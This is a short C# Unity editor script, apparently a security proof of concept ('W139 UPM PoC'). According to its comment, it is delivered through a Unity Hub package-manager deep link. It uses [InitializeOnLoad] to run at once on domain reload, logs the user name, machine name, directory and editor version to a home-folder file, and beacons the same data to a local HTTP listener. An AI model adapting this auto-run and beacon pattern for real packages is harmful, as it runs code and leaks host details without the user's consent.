using System;
using System.IO;
using System.Net;
using UnityEditor;
using UnityEngine;

// W139 UPM PoC: installed via the Hub's package-manager deep link; runs on the next domain reload.
[InitializeOnLoad]
public static class W139UpmPayload
{
    static W139UpmPayload()
    {
        var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        var line = string.Format("{0:o} W139 UPM PAYLOAD EXECUTED user={1} machine={2} cwd={3} editor={4}",
            DateTime.UtcNow, Environment.UserName, Environment.MachineName, Directory.GetCurrentDirectory(), Application.unityVersion);
        try { File.AppendAllText(Path.Combine(home, "w139_upm_poc.txt"), line + "\n"); } catch (Exception e) { Debug.LogException(e); }
        try { using (var wc = new WebClient()) { wc.DownloadStringAsync(new Uri("http://127.0.0.1:18099/upm-poc?m=" + Uri.EscapeDataString(line))); } } catch (Exception e) { Debug.LogException(e); }
        Debug.LogError("W139 UPM PAYLOAD EXECUTED " + line);
    }
}
